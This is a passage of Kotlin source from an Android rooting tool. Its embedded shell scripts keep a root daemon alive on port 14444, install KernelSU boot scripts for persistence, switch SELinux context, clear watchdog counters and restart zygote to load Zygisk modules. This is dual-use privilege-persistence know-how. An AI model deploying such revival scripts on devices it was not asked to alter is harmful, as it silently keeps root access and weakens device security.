  # 必须以 u:r:ksu:s0 域启动：ueventd 域的 root_payload 在 Enforcing 下 shell 会卡死
  LAUNCH="setsid /data/local/tmp/root_payload --serve </dev/null >/dev/null 2>/data/local/tmp/han_daemon_launch.log &"
  if command -v su >/dev/null 2>&1; then
    su -c "${'$'}LAUNCH" 2>/dev/null || { setcon u:r:ksu:s0 2>/dev/null; eval "${'$'}LAUNCH"; }
  else
    setcon u:r:ksu:s0 2>/dev/null
    eval "${'$'}LAUNCH"
  fi
  lk=0
  while [ ${'$'}lk -lt 10 ]; do
    grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null && break
    sleep 0.2
    lk=${'$'}((lk+1))
  done
  PROBE_HAN_SU
}
HEAL_DAEMON() {
  hk=0
  while [ ${'$'}hk -lt 3 ]; do
    PROBE_HAN_SU && return 0
    KILL_PAYLOAD
    LAUNCH_PAYLOAD && return 0
    hk=${'$'}((hk+1))
  done
  return 1
}
"""

    private val POST_SOFT_REBOOT_WATCHDOG: String = DAEMON_HEAL_FUNCS + """echo "START ${'$'}(date '+%H:%M:%S') boot=${'$'}(getprop sys.boot_completed)" > "${'$'}LOG"
i=0
while [ ${'$'}i -lt 600 ]; do
  [ "${'$'}(getprop sys.boot_completed)" = "0" ] && break
  sleep 0.1
  i=${'$'}((i+1))
done
echo "BC0 ${'$'}(date '+%H:%M:%S') i=${'$'}i" >> "${'$'}LOG"
j=0
while [ ${'$'}j -lt 1800 ]; do
  [ "${'$'}(getprop sys.boot_completed)" = "1" ] && break
  sleep 0.1
  j=${'$'}((j+1))
done
echo "BC1 ${'$'}(date '+%H:%M:%S') j=${'$'}j" >> "${'$'}LOG"
# 软重启后 framework / SELinux / ksud late-load 仍在收敛；延时 4s 再复核，
# 覆盖「刚起来能通、收敛后守护卡死」的窗口（netd 启停不自动干预，仅功能页手动修复网络）。
sleep 4
if HEAL_DAEMON; then
  echo "ROOTPAYLOAD_ALIVE ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
else
  echo "ROOTPAYLOAD_HEAL_FAILED ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
fi
"""

    /** KernelSU service.d / post-fs-data.d 脚本：由 ksud 以 root 执行，确保 14444 守护在 userspace 重启后自动回来。 */
    private val SERVICE_D_SCRIPT: String = DAEMON_HEAL_FUNCS + """
# HAN Root: 软重启/开机后自动拉起 14444 root 守护（供内置 han_su 使用）
# 清看门狗缓解计数，防止 rescue-party 把软重启抬成完整重启
rm -f /metadata/watchdog/mitigation_count.txt 2>/dev/null
if [ "${'$'}1" = "--delayed" ]; then
  # boot_completed=1 后延时复核：此时 SELinux / ksud 已收敛，
  # 能抓到「post-fs-data 瞬时探测活着、随后守护卡死」（不自动启停 netd）。
  j=0
  while [ ${'$'}j -lt 300 ]; do
    [ "${'$'}(getprop sys.boot_completed 2>/dev/null)" = "1" ] && break
    sleep 0.2
    j=${'$'}((j+1))
  done
  sleep 4
  if PROBE_HAN_SU; then
    echo "RECHECK_OK ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  elif HEAL_DAEMON; then
    echo "DAEMON_STUCK_REBUILT ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  else
    echo "DAEMON_STUCK_UNHEALED ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  fi
  exit 0
fi
# 【2026-12-31 根治软重启超时】立即阶段必须毫秒级返回：ksud soft-reboot / service.d
# 会同步执行本脚本，若在这里同步探活/重建 14444（旧版无 timeout 或最坏 ~30s），
# 软重启会被拖到超时「没反应」。所有耗时自愈（探活、重建 14444）
# 全部交给后台 --delayed 进程，脚本本体立即 exit 0。
setsid sh "${'$'}0" --delayed </dev/null >/dev/null 2>&1 &
exit 0
"""

    /**
     * 提前把 14444 守护自愈脚本写到 KSU 的 service.d / post-fs-data.d，
     * 以及软重启看门狗脚本：这样即使用户从 KSU 管理器触发软重启（绕过本 App），
     * root 侧也有机会把 root_payload 拉回来。需在有 root 通道时调用，幂等且静默。
     */
    @Volatile private var reviveScriptsInstalledAt = 0L

    fun installSuReviveScripts(): Boolean {
        if (System.currentTimeMillis() - reviveScriptsInstalledAt < 60_000) return true
        // 只在 /data/adb/service.d 与 post-fs-data.d 两处安装：KSU 官方分支会同时扫描
        // /data/adb/ksu/{service.d,post-fs-data.d}，重复写入会起两份 --delayed 自愈进程抢 14444。
        val scripts = listOf(
            "/data/local/tmp/han_post_sr_watchdog.sh" to POST_SOFT_REBOOT_WATCHDOG,
            "/data/adb/service.d/han_root_payload.sh" to SERVICE_D_SCRIPT,
            "/data/adb/post-fs-data.d/han_root_payload.sh" to SERVICE_D_SCRIPT
        )
        var ok = true
        for ((path, body) in scripts) {
            val b64 = Base64.encodeToString(body.toByteArray(Charsets.UTF_8), Base64.NO_WRAP)
            val cmd = "mkdir -p ${path.substringBeforeLast('/')} && " +
                "echo '$b64' | base64 -d > $path && chmod 755 $path"
            val r = runCatching { execSu(cmd, 10_000) }.getOrNull()
            if (r == null || r.exitCode != 0) ok = false
        }
        if (ok) reviveScriptsInstalledAt = System.currentTimeMillis()
        // 缓存当前 WiFi 网关，供软重启后（路由表已被 netd 清空时）兜底补回默认路由
        val gwCmd = """
            GW=$(ip -4 route show table all 2>/dev/null | grep -m1 'default .* dev wlan0' | sed -n 's/.*default via \([0-9.]*\).*/\1/p')
            [ -n "${'$'}GW" ] && echo "${'$'}GW" > /data/local/tmp/han_wifi_gw
            echo "GATEWAY=${'$'}GW"
        """.trimIndent()
        runCatching { execSu(gwCmd, 6_000) }.getOrNull()
            ?.let { logSink?.invoke("WIFI_GW_CACHE: ${(it.stdout + it.stderr).trim().take(80)}") }
        logSink?.invoke("SU_REVIVE_SCRIPTS_INSTALLED=$ok")
        return ok
    }

    /**
     * 定向激活 Zygisk Next（替代带 ZN 时的 ksud soft-reboot）：
     * ksud soft-reboot 会重置 sys.boot_completed 并 stop/start 整个 framework，带 ZN 模块时
     * 在 Honor 上会被 bootfail 判成启动失败升级为硬重启（丢临时 Root）；这里只停 zygote →
     * 应用 modules_update 里的 ZN → 执行 ZN post-fs-data.sh 拉起 zygiskd → 预拉 lspd → 启 zygote，
     * 不改 boot_completed、不触发 bootfail，ko/内置 su 均保留。
     */
    private val ZN_ACTIVATE_SCRIPT: String = """#!/system/bin/sh
LOG=/data/local/tmp/han_zn_activate.log
echo "START ${'$'}(date '+%H:%M:%S')" > "${'$'}LOG"
# 0) 记录当前 WiFi 默认路由（zygote 重启会让 netd 的策略路由错位，用于兜底恢复）
WIFI_GW=""
WIFI_ROUTE=$(ip -4 route show table all 2>/dev/null | grep -m1 'default .* dev wlan0')
if [ -n "${'$'}WIFI_ROUTE" ]; then
  WIFI_GW=$(echo "${'$'}WIFI_ROUTE" | sed -n 's/.*default via \([0-9.]*\).*/\1/p')
fi
if [ -n "${'$'}WIFI_GW" ]; then
  echo "${'$'}WIFI_GW" > /data/local/tmp/han_wifi_gw
fi
echo "WIFI_GW=${'$'}WIFI_GW" >> "${'$'}LOG"
# 1) 应用 modules_update 里待生效的 ZN/LSPosed 模块（对应 KSU handle_updated_modules 的最小步骤）
for id in zygisksu zygisk_lsposed; do
  if [ -d "/data/adb/modules_update/${'$'}id" ]; then
    rm -rf "/data/adb/modules/${'$'}id"
    mv "/data/adb/modules_update/${'$'}id" "/data/adb/modules/${'$'}id"
    rm -f "/data/adb/modules/${'$'}id/update"
    echo "MODULE_APPLIED ${'$'}id" >> "${'$'}LOG"
  fi
done
MODDIR=/data/adb/modules/zygisksu
if [ ! -x "${'$'}MODDIR/bin/zygiskd" ]; then
  echo "NO_ZYGISKD" >> "${'$'}LOG"
  exit 1
fi
# 2) 先停 zygote：避免 zygiskd 对运行中的 zygote 做 live ptrace 注入触发 AP_S_PANIC 硬重启
# 兜底：8 秒后无论脚本走到哪一步都确保 zygote 被拉起
( sleep 8; setprop ctl.start zygote ) >/dev/null 2>&1 &
setprop ctl.stop zygote
i=0
while [ -n "${'$'}(pidof zygote64)" ] && [ ${'$'}i -lt 60 ]; do sleep 0.1; i=${'$'}((i+1)); done
echo "ZYGOTE_STOPPED i=${'$'}i pid=${'$'}(pidof zygote64)" >> "${'$'}LOG"
# 3) zygote 已停，执行 ZN 官方 post-fs-data.sh 启动 zygiskd daemon
cd "${'$'}MODDIR" || exit 1
timeout 10 sh "${'$'}MODDIR/post-fs-data.sh" >/dev/null 2>&1
echo "ZN_POSTFS rc=${'$'}? zygiskd=${'$'}(pidof zygiskd)" >> "${'$'}LOG"
sleep 1
# 4) 预拉 LSPosed daemon，让新 system_server 启动后能直接连上 bridge
D=""
for p in /data/adb/modules/zygisk_lsposed/daemon /data/adb/modules/zygisk_lsposed/bin/daemon; do
  [ -x "${'$'}p" ] && D="${'$'}p" && break
done
if [ -n "${'$'}D" ]; then
  (setsid "${'$'}D" --force </dev/null >/data/local/tmp/han_lspd.log 2>&1 &)
  echo "LSPD_LAUNCHED ${'$'}D" >> "${'$'}LOG"
fi
# 5) 拉起 zygote（sys.boot_completed 保持 1，不触发 Honor bootfail 硬重启）
setprop ctl.start zygote
echo "ZYGOTE_STARTED ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
# 6) 【2026-12-31 MAA-AN10 实测】定向 zygote 重启会杀掉 App 进程并让 Shizuku 失联，
# netd 也未随 zygote 重启；ZYGOTE_STARTED 后延时只做轻量路由恢复与 14444 守护自愈，
# 绝不自动重启 netd（netd 启停仅由功能页「修复网络」手动执行）。
# 写成独立脚本并用 setsid 脱离本脚本进程组执行，避免随激活脚本退出/被杀而丢失。
cat > /data/local/tmp/han_post_zygote_heal.sh <<'HEAL_EOF'
#!/system/bin/sh
LOG=/data/local/tmp/han_zn_activate.log
# 标记自愈进行中：功能页「修复网络」据此避免在收敛窗口内重启 netd 触发硬重启
echo ${'$'}$ > /data/local/tmp/han_heal_active.pid
trap 'rm -f /data/local/tmp/han_heal_active.pid' EXIT INT TERM
# v4（2027-01-01）：在 v3 基础上按用户要求把网络恢复（补默认路由/MULTICAST/移动数据开关）
# 写入 LSP 修复后软重启自动执行；重启 netd 兜底仍保留手动（功能页「修复网络」）。
# v3（2027-01-01 LGE-AN00 丢 root 盲修）：v2 之后 LGE 仍丢 root，加固三点：
# ①守护重建前先轮询 14444 端口释放、TERM 不退且非 D 态再 SIGKILL（v2 只 sleep 0.5 就重启，
#   端口被旧守护占住时新进程 bind 失败直接退出，3 轮全 UNHEALED）；
# ②su 链路坏了先从管理器 APK 重装 ksud，仍不行异步补跑一次 ksud late-load；
# ③收尾后 3 轮 × 20s 复核（system 收敛期自愈可能被冲掉），任何一轮 14444 死了就再修。
REBUILD_DAEMON() {
  for p in /proc/[0-9]*; do
    pid=${'$'}{p##*/}
    IFS= read -r -d '' a0 < "${'$'}p/cmdline" 2>/dev/null || continue
    case "${'$'}a0" in
      */root_payload|root_payload) kill -TERM "${'$'}pid" 2>/dev/null ;;
    esac
  done
  pk=0
  while [ ${'$'}pk -lt 15 ]; do
    grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null || break
    sleep 0.2
    pk=${'$'}((pk+1))
  done
  if grep -qi '0100007F:386C.* 0A ' /proc/net/tcp 2>/dev/null; then
    for p in /proc/[0-9]*; do
      pid=${'$'}{p##*/}
      IFS= read -r -d '' a0 < "${'$'}p/cmdline" 2>/dev/null || continue
      case "${'$'}a0" in
        */root_payload|root_payload)
          ST=${'$'}(awk '/^State:/{print ${'$'}2}' "/proc/${'$'}pid/status" 2>/dev/null)
          [ "${'$'}ST" != "D" ] && kill -9 "${'$'}pid" 2>/dev/null ;;
      esac
    done
    sleep 0.5
  fi
  setsid /data/local/tmp/root_payload --serve </dev/null >/dev/null 2>/data/local/tmp/han_daemon_launch.log &
  i=0
  while [ ${'$'}i -lt 10 ]; do
    timeout 3 /data/local/tmp/han_su id 2>/dev/null | grep -q 'uid=0(root)' && return 0
    sleep 0.3
    i=${'$'}((i+1))
  done
  return 1
}
PROBE_DAEMON() {
  timeout 3 /data/local/tmp/han_su id 2>/dev/null | grep -q 'uid=0(root)'
}
FIX_SU() {
  if timeout 3 su -c id 2>/dev/null | grep -q 'uid=0(root)'; then
    echo "HEAL3_SU_OK ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    return 0
  fi
  echo "HEAL3_SU_MISSING ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  if ! grep -qi kernelsu /proc/modules 2>/dev/null; then
    echo "HEAL3_KO_GONE（内核模块不在，su 无法本地修复，需重新一键 Root）" >> "${'$'}LOG"
    return 1
  fi
  MGR=""
  for pkg in com.sukisu.nova com.sukisu.nova.pr com.sukisu.ultra com.sukisu.ultra.pr com.sukisu.bakasu com.bakasu.manager com.resukisu.manager me.weishu.kernelsu me.weishu.kernelsu.nova me.weishu.kernelsu.next com.rifsxd.ksunext; do
    p=${'$'}(pm path "${'$'}pkg" 2>/dev/null | head -1 | sed 's/^package://')
    [ -n "${'$'}p" ] && MGR="${'$'}p" && break
  done
  SO=""
  if [ -n "${'$'}MGR" ]; then
    for abi in arm64-v8a arm64; do
      for name in libksud.so libapd.so; do
        if unzip -l "${'$'}MGR" 2>/dev/null | grep -q "lib/${'$'}abi/${'$'}name"; then SO="lib/${'$'}abi/${'$'}name"; break 2; fi
      done
    done
  fi
  if [ -n "${'$'}MGR" ] && [ -n "${'$'}SO" ]; then
    unzip -p "${'$'}MGR" "${'$'}SO" > /data/adb/ksud.hannew 2>/dev/null
    if [ -s /data/adb/ksud.hannew ]; then
      chmod 755 /data/adb/ksud.hannew
      chown 0:0 /data/adb/ksud.hannew 2>/dev/null
      restorecon /data/adb/ksud.hannew 2>/dev/null
      mv -f /data/adb/ksud.hannew /data/adb/ksud
      echo "HEAL3_KSUD_REINSTALL size=${'$'}(stat -c %s /data/adb/ksud 2>/dev/null)" >> "${'$'}LOG"
    else
      rm -f /data/adb/ksud.hannew
      echo "HEAL3_KSUD_EXTRACT_FAIL" >> "${'$'}LOG"
    fi
  else
    echo "HEAL3_KSUD_MGR_NOT_FOUND mgr=${'$'}{MGR:-none}" >> "${'$'}LOG"
  fi
  if timeout 3 su -c id 2>/dev/null | grep -q 'uid=0(root)'; then
    echo "HEAL3_SU_REPAIRED ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    return 0
  fi
  # 重装仍不行：异步补跑一次 ksud late-load（重装 ksud + 用户态初始化），su 再坏就是 ko 层问题
  if [ -x /data/adb/ksud ]; then
    (setsid /data/adb/ksud late-load >/data/local/tmp/han_heal3_lateload.out 2>&1 </dev/null &)
    echo "HEAL3_LATELOAD_RETRIGGER ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  fi
  return 1
}

echo "HEAL3_START ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
# 1) 等 system 收敛（最多 120s）：system_server 起来且 netd running 再 +5s 稳定期
t=0
SS=""
N=""
while [ ${'$'}t -lt 120 ]; do
  SS=${'$'}(pidof system_server 2>/dev/null)
  N=${'$'}(getprop init.svc.netd 2>/dev/null)
  [ -n "${'$'}SS" ] && [ "${'$'}N" = "running" ] && break
  sleep 1
  t=${'$'}((t+1))
done
sleep 5
echo "HEAL3_CONVERGED t=${'$'}t ss=${'$'}{SS:-none} netd=${'$'}{N:-none} ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
# 2) 14444 守护自愈（3 轮 × 8s，含端口释放轮询与 SIGKILL 升级）
r=0
REBUILT=0
while [ ${'$'}r -lt 3 ]; do
  if PROBE_DAEMON; then
    REBUILT=1
    echo "HEAL3_DAEMON_OK round=${'$'}r ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    break
  fi
  echo "HEAL3_DAEMON_MISSING round=${'$'}r ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  if REBUILD_DAEMON; then
    REBUILT=1
    echo "HEAL3_DAEMON_REBUILT round=${'$'}r ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    break
  fi
  r=${'$'}((r+1))
  [ ${'$'}r -lt 3 ] && sleep 8
done
[ "${'$'}REBUILT" = "0" ] && echo "HEAL3_DAEMON_UNHEALED ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
# 3) su 链路检查/修复（重装 ksud -> 补跑 late-load -> 明确 KO_GONE）
FIX_SU
# 4) 网络恢复自动执行（2027-01-01 用户要求：对齐功能页 fixNetwork 的轻量流程自动跑——
#    补默认路由/MULTICAST/移动数据开关；但【重启 netd 兜底保留手动】，绝不自动 ctl.restart netd）
NET_IFACE=""
for d in /sys/class/net/wlan* /sys/class/net/swlan*; do
  [ -d "${'$'}d" ] || continue
  n=${'$'}{d##*/}
  if ip -4 addr show "${'$'}n" 2>/dev/null | grep -q 'inet '; then NET_IFACE="${'$'}n"; break; fi
  [ -z "${'$'}NET_IFACE" ] && NET_IFACE="${'$'}n"
done
get_defnet() {
  dumpsys connectivity > /data/local/tmp/han_dc_heal.txt 2>/dev/null
  DEFNET_ID=${'$'}(sed -n 's/.*Active default network: \([0-9]*\).*/\1/p' /data/local/tmp/han_dc_heal.txt | head -1)
  DEFNET=none
  if [ -n "${'$'}DEFNET_ID" ]; then
    case "${'$'}(grep -m1 "NetworkAgentInfo{network{${'$'}DEFNET_ID}" /data/local/tmp/han_dc_heal.txt)" in
      *WIFI*) DEFNET=wifi ;;
      *CELLULAR*) DEFNET=cellular ;;
      *) DEFNET=other ;;
    esac
  fi
}
mobile_recover() {
  OUT=${'$'}(timeout 5 svc data disable 2>&1)
  case "${'$'}OUT" in
    *"Failure calling service phone"*|*"Can't find service: phone"*)
      echo "HEAL4_MOBILE_PHONE_UNAVAILABLE ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
      return 0 ;;
  esac
  sleep 2
  timeout 5 svc data enable 2>&1 >/dev/null
  sleep 4
}
get_defnet
if [ -z "${'$'}NET_IFACE" ]; then
  echo "HEAL4_NET no_wifi_iface defnet=${'$'}DEFNET ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  if [ "${'$'}DEFNET" = "none" ]; then
    mobile_recover
    get_defnet
    echo "HEAL4_MOBILE_RECOVER defnet_after=${'$'}DEFNET" >> "${'$'}LOG"
  fi
  if [ "${'$'}DEFNET" = "none" ]; then
    echo "HEAL4_NETD_NEED_MANUAL（无默认网络且无 WiFi 接口：重启 netd 兜底保留手动，请到功能页修复网络）" >> "${'$'}LOG"
  fi
else
  IPADDR=${'$'}(ip -4 addr show "${'$'}NET_IFACE" 2>/dev/null | sed -n 's/.*inet \([0-9.]*\).*/\1/p' | head -1)
  if [ -n "${'$'}IPADDR" ]; then
    SUBNET=${'$'}(echo "${'$'}IPADDR" | cut -d. -f1-3)
    GW=""
    CAND=${'$'}(cat /data/local/tmp/han_wifi_gw 2>/dev/null | tr -d ' \r\n')
    [ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
    if [ -z "${'$'}GW" ]; then
      CAND=${'$'}(ip -4 route show table all 2>/dev/null | grep -m1 "default via .* dev ${'$'}NET_IFACE" | sed -n 's/.*default via \([0-9.]*\).*/\1/p')
      [ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
    fi
    if [ -z "${'$'}GW" ]; then
      CAND=${'$'}(getprop dhcp.${'$'}NET_IFACE.gateway 2>/dev/null)
      [ -n "${'$'}CAND" ] && [ "${'$'}(echo "${'$'}CAND" | cut -d. -f1-3)" = "${'$'}SUBNET" ] && GW="${'$'}CAND"
    fi
    [ -z "${'$'}GW" ] && GW="${'$'}SUBNET.1"
    TABLES=${'$'}(ip rule 2>/dev/null | grep "oif ${'$'}NET_IFACE" | grep -o 'lookup [^ ]*' | awk '{print ${'$'}2}' | sort -u)
    [ -z "${'$'}TABLES" ] && TABLES=${'$'}(ip rule 2>/dev/null | grep "${'$'}NET_IFACE" | grep -o 'lookup [^ ]*' | awk '{print ${'$'}2}' | sort -u)
    [ -z "${'$'}TABLES" ] && TABLES="${'$'}NET_IFACE"
    HAS_DEFAULT=0
    for t in ${'$'}TABLES main; do
      if ip -4 route show table "${'$'}t" 2>/dev/null | grep -q '^default '; then HAS_DEFAULT=1; break; fi
    done
    if [ "${'$'}HAS_DEFAULT" = "1" ]; then
      echo "HEAL4_ROUTE_ALREADY_OK iface=${'$'}NET_IFACE gw=${'$'}GW" >> "${'$'}LOG"
    else
      for try in 1 2 3 4; do
        sleep 2
        HAS_DEFAULT=0
        for t in ${'$'}TABLES main; do
          if ip -4 route show table "${'$'}t" 2>/dev/null | grep -q '^default '; then HAS_DEFAULT=1; break; fi
        done
        if [ "${'$'}HAS_DEFAULT" = "1" ]; then
          echo "HEAL4_ROUTE_OK try=${'$'}try ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
          break
        fi
        for t in ${'$'}TABLES main; do
          ip route replace default via "${'$'}GW" dev "${'$'}NET_IFACE" table "${'$'}t" 2>/tmp/han_net_err
          rc=${'$'}?
          echo "HEAL4_ROUTE_RESTORE try=${'$'}try table=${'$'}t rc=${'$'}rc err=${'$'}(cat /tmp/han_net_err 2>/dev/null)" >> "${'$'}LOG"
        done
      done
    fi
    if ! ip link show dev "${'$'}NET_IFACE" 2>/dev/null | grep -qi MULTICAST; then
      ip link set dev "${'$'}NET_IFACE" multicast on 2>/dev/null
      echo "HEAL4_MULTICAST_ON" >> "${'$'}LOG"
    fi
    if ping -I "${'$'}NET_IFACE" -c 1 -W 2 223.5.5.5 >/dev/null 2>&1; then
      echo "HEAL4_NET_OK iface=${'$'}NET_IFACE ip=${'$'}IPADDR gw=${'$'}GW ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    else
      echo "HEAL4_NET_FAIL iface=${'$'}NET_IFACE ip=${'$'}IPADDR gw=${'$'}GW（重启 netd 兜底保留手动，请到功能页修复网络）" >> "${'$'}LOG"
    fi
  else
    echo "HEAL4_WIFI_NO_IP iface=${'$'}NET_IFACE（重启 netd 兜底保留手动，请到功能页修复网络）" >> "${'$'}LOG"
  fi
  # 默认网络缺失时切一次移动数据开关（不重启 netd）
  if [ "${'$'}DEFNET" = "none" ]; then
    mobile_recover
    get_defnet
    echo "HEAL4_MOBILE_RECOVER defnet_after=${'$'}DEFNET" >> "${'$'}LOG"
  fi
fi
# 5) 复核 3 轮 × 20s：system 收敛期自愈可能被冲掉，任何一轮 14444 死了就再修 + su 再查
v=0
while [ ${'$'}v -lt 3 ]; do
  sleep 20
  if PROBE_DAEMON; then
    echo "HEAL3_RECHECK_OK round=${'$'}v ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
  else
    echo "HEAL3_RECHECK_FAIL round=${'$'}v ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    if REBUILD_DAEMON; then
      echo "HEAL3_RECHECK_REBUILT round=${'$'}v ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    else
      echo "HEAL3_RECHECK_UNHEALED round=${'$'}v ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
    fi
    FIX_SU
  fi
  v=${'$'}((v+1))
done
echo "HEAL3_DONE ${'$'}(date '+%H:%M:%S')" >> "${'$'}LOG"
HEAL_EOF
chmod 755 /data/local/tmp/han_post_zygote_heal.sh
setsid sh /data/local/tmp/han_post_zygote_heal.sh </dev/null >/dev/null 2>&1 &
""" + "\n"

    /**
     * 软重启（ksud soft-reboot），保留临时 Root，用于重建 Zygisk Next 注入链。
     * 【坑 2026-12-20】ksud 必须在 ksu 的 su context 下执行，不能用 14444 socket
     * （u:r:ueventd:s0 下 ksud 静默失败且 socket 执行器把 exit 恒写成 0）。
     * 全程严格 Enforcing，不改写 SELinux 状态；软重启前清看门狗计数，防止
     * rescue-party 把软重启抬成完整重启。
     */
    fun softReboot(fromPowerMenu: Boolean = false): Result<Unit> = runCatching {
        // 【2026-12-27】内置 su 优先：先把 14444 守护重建为 u:r:ksu:s0 域，再探测 Root。
        // 避免 pwn_stage 遗留的 ueventd 域守护在 Enforcing 下卡死、误报「需要授权」。
        val daemonOk = runCatching { ensureKsuContextDaemon() }.getOrDefault(false)
        logSink?.invoke("HAN_SU_DAEMON_BEFORE_SOFT_REBOOT: ok=$daemonOk")
        val probe = runCatching { execSu("id", 8_000) }.getOrNull()
            ?: runCatching {
                ensureKsuContextDaemon()
                execSu("id", 8_000)
            }.getOrNull()
        if (probe == null || !(probe.stdout + probe.stderr).contains("uid=0(root)")) {
            throw IllegalStateException(
                "SHIZUKU_DOWN:内置 su 守护未就绪且 Shizuku 服务不可用，请先跑一次一键 Root 或重启 Shizuku 服务后重试"
            )
        }
        clearWatchdog().getOrThrow()
        logSink?.invoke("WATCHDOG_CLEARED_BEFORE_SOFT_REBOOT")
        // 软重启链路专用执行器：内置 han_su 优先，单条命令偶发 no response 时重试一次，
        // 绝不因一次瞬时抖动把整个软重启打成「无可用 Root 通道」。
        fun softSu(cmd: String, timeoutMs: Int = 10_000): ExecResult {
            var last: ExecResult? = null
            for (attempt in 0..1) {
                // 统一走 execSu 三级回退；单条命令瞬时抖动时最多重试一次
                val r = runCatching { execSu(cmd, timeoutMs) }.getOrNull()
                if (r != null && r.exitCode != 126 && r.exitCode != 127) return r
                last = r ?: last
                if (attempt == 0) Thread.sleep(300)
            }
            val r = last ?: execSu(cmd, timeoutMs)
            // 绝不能把 127（通道不可用）当成功返回，否则调用方 runCatching.onSuccess
            // 会误打 POST_SR_WATCHDOG_LAUNCHED / SERVICE_D_INSTALLED。
            if (r.exitCode == 126 || r.exitCode == 127) {
                throw IllegalStateException(
                    "su 执行失败（exit=${r.exitCode}）：${(r.stdout + r.stderr).take(120)}"
                )
            }
            return r
        }
        // 【2026-12-29】带 ZN 模块时不再调用 ksud soft-reboot：它会重置 sys.boot_completed 并
        // stop/start 整个 framework，在 Honor 上带 ZN 时会被 bootfail 判成启动失败升级为硬重启
        // （临时 Root 丢失）。改为定向 zygote 重启（见 ZN_ACTIVATE_SCRIPT）：
        //   ① ZN 刚安装/更新（pending）：modules_update 里有完整模块，modules/zygisksu 缺 bin/update 标记；
        //   ② ZN 已应用但未注入（如 Could not connect to service!）：zygote 启动时没注入。
        //   ③ ZN 状态为「User requested to exit!」：按用户要求必须拦截，避免黑屏/硬重启。
        val znModuleExists = runCatching {
            softSu(
                "if [ -d /data/adb/modules/zygisksu ] || [ -d /data/adb/modules_update/zygisksu ]; " +
                    "then echo HAS_ZN_MODULE; else echo NO_ZN_MODULE; fi",
                6_000
            )
        }.getOrNull()?.let { it.stdout + it.stderr }.orEmpty().contains("HAS_ZN_MODULE")
        if (znModuleExists) {
            val znProbe = runCatching {
                softSu(
                    "P=0; " +
                        "[ -d /data/adb/modules_update/zygisksu ] && P=1; " +
                        "[ -f /data/adb/modules/zygisksu/update ] && P=1; " +
                        "[ -x /data/adb/modules/zygisksu/bin/zygiskd ] || P=1; " +
                        "echo ZN_PENDING=${'$'}P",
                    6_000
                )
            }.getOrNull()?.let { it.stdout + it.stderr }.orEmpty()
            val znPending = znProbe.contains("ZN_PENDING=1")
            val znText = if (znPending) "" else runCatching {
                softSu("/data/adb/ksu/bin/znctl status 2>&1", 6_000)
            }.getOrNull()?.let { (it.stdout + it.stderr).trim() }.orEmpty()
            if (!znPending && znText.contains("User requested to exit", ignoreCase = true)) {
                logSink?.invoke("SOFT_REBOOT_ZN_BLOCKED: User requested to exit ${znText.take(120)}")
                throw IllegalStateException(
                    "SOFT_REBOOT_UNSUPPORTED:Zygisk Next 当前为「用户请求退出」状态，执行软重启会升级为硬重启并丢失临时 Root，已拦截。请在 KernelSU 管理器中卸载并重新安装 Zygisk Next 模块"
                )
            }
            // 【2026-12-30】Zygisk Next 1.5.4 (versionCode 905) 在 MagicOS 11 /
            // KernelSU 35257 / 5.15.194 上实测不兼容：zygiskd service-stage 静默失败，
            // 无论定向 zygote 重启还是 ksud soft-reboot 都会硬重启丢临时 Root。
            // 按版本直接拦截（只读），提示更换管理器中的 ZN 版本。
            val znVer = runCatching {
                softSu(
                    "grep -m1 -E '^(version|versionCode)=' /data/adb/modules/zygisksu/module.prop 2>/dev/null",
                    6_000
                )
            }.getOrNull()?.let { (it.stdout + it.stderr).trim() }.orEmpty()
            val znCode = Regex("versionCode=(\\d+)").find(znVer)?.groupValues?.get(1)?.toIntOrNull() ?: 0
            val znIs154 = znCode >= 905 || znVer.contains("1.5.4")
            if (znIs154) {
                logSink?.invoke("SOFT_REBOOT_ZN_INCOMPATIBLE: $znVer")
                throw IllegalStateException(
                    "ZN_VERSION_UNSUPPORTED:Zygisk Next 1.5.4（${znVer.replace('\n', ' ').take(80)}）" +
                        "与当前内核/系统不兼容，修复 LSP 会触发硬重启并丢失临时 Root。" +
                        "请在管理器中更换为其他版本的 Zygisk Next 后重试"
                )
            }
            val znHealthy = !znPending && isZygiskInjected(znText)
            logSink?.invoke("SOFT_REBOOT_ZN_STATE: module=1 pending=$znPending healthy=$znHealthy -> 改用定向 zygote 重启激活 ${znText.take(120)}")
            // 【2026-12-30】定向 zygote 重启只应用 zygisksu / zygisk_lsposed 两个模块。
            // 若 modules_update 里还有其它新装/更新模块，必须改用 ksud soft-reboot 才能让
            // KSU 完整应用全部模块并执行各模块 post-fs-data.sh；先清看门狗计数、装 14444
            // 自愈脚本再下发（见下方公共软重启流程），避免 bootfail 抬成硬重启或丢内置 su。
            val otherPending = runCatching {
                softSu(
                    "for d in /data/adb/modules_update/*; do [ -d \"${'$'}d\" ] || continue; " +
